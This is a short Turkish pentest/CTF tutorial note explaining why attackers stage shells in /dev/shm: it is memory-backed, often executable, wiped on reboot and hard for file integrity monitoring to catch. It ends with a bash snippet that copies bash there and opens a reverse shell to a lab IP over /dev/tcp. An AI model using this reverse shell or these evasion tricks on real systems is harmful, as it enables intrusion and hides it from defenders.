## /dev/shm içine shell yazma sepebleri

+ **Eğer Shelimiz Hemen Ölüyorsa**
  
  ###  `/dev/shm` Neden Tercih Edilir?
  
  Sızma testlerinde ve CTF senaryolarında `/dev/shm` dizini, diğer geçici dizinlere göre önemli avantajlar sunar:
  
  *   **Bellek Tabanlı ve Hızlıdır (tmpfs):** `/dev/shm` bir `tmpfs` dosya sistemidir, yani dosyalar diske değil doğrudan RAM'de (bellekte) tutulur. Bu, dosya okuma/yazma işlemlerini son derece hızlı hale getirir ve disk G/Ç darboğazlarını ortadan kaldırır.
  *   **Genellikle Çalıştırma İzni Vardır (`noexec` Yok):** Birçok Linux dağıtımında `/dev/shm` varsayılan olarak `noexec` seçeneği olmadan bağlanır. Bu, indirilen bir script veya binary'nin doğrudan bu dizinden çalıştırılabilmesi anlamına gelir. Eğer yönetici `noexec` ayarını etkinleştirmişse, bu yöntem işe yaramaz ve `execve()` sistem çağrısı başarısız olur.
  *   **İz Bırakmaz ve Temizlenir:** `tmpfs` olduğu için sistem yeniden başlatıldığında içeriği tamamen silinir. Bu, saldırganın sistemde kalıcı iz bırakma ihtiyacını ortadan kaldırır ve temizlik gerektirmez. Ayrıca, `/dev/shm` genellikle `1777` izinlerine sahiptir, yani herhangi bir kullanıcı buraya yazabilir.
  *   **Tespit Edilmesi Daha Zordur:** Dosyalar diske yazılmadığı için geleneksel disk tabanlı dosya bütünlüğü izleme sistemleri (FIM) tarafından tespit edilmeleri daha zordur. Bu da onu "dosyasız" (fileless) saldırılar için cazip bir konum haline getirir.

## bash kopy ile shell

```bash
cp /bin/bash /dev/shm/bash
chmod +x /dev/shm/bash
/dev/shm/bash -c '/dev/shm/bash -i >& /dev/tcp/10.10.14.24/443 0>&1'
```
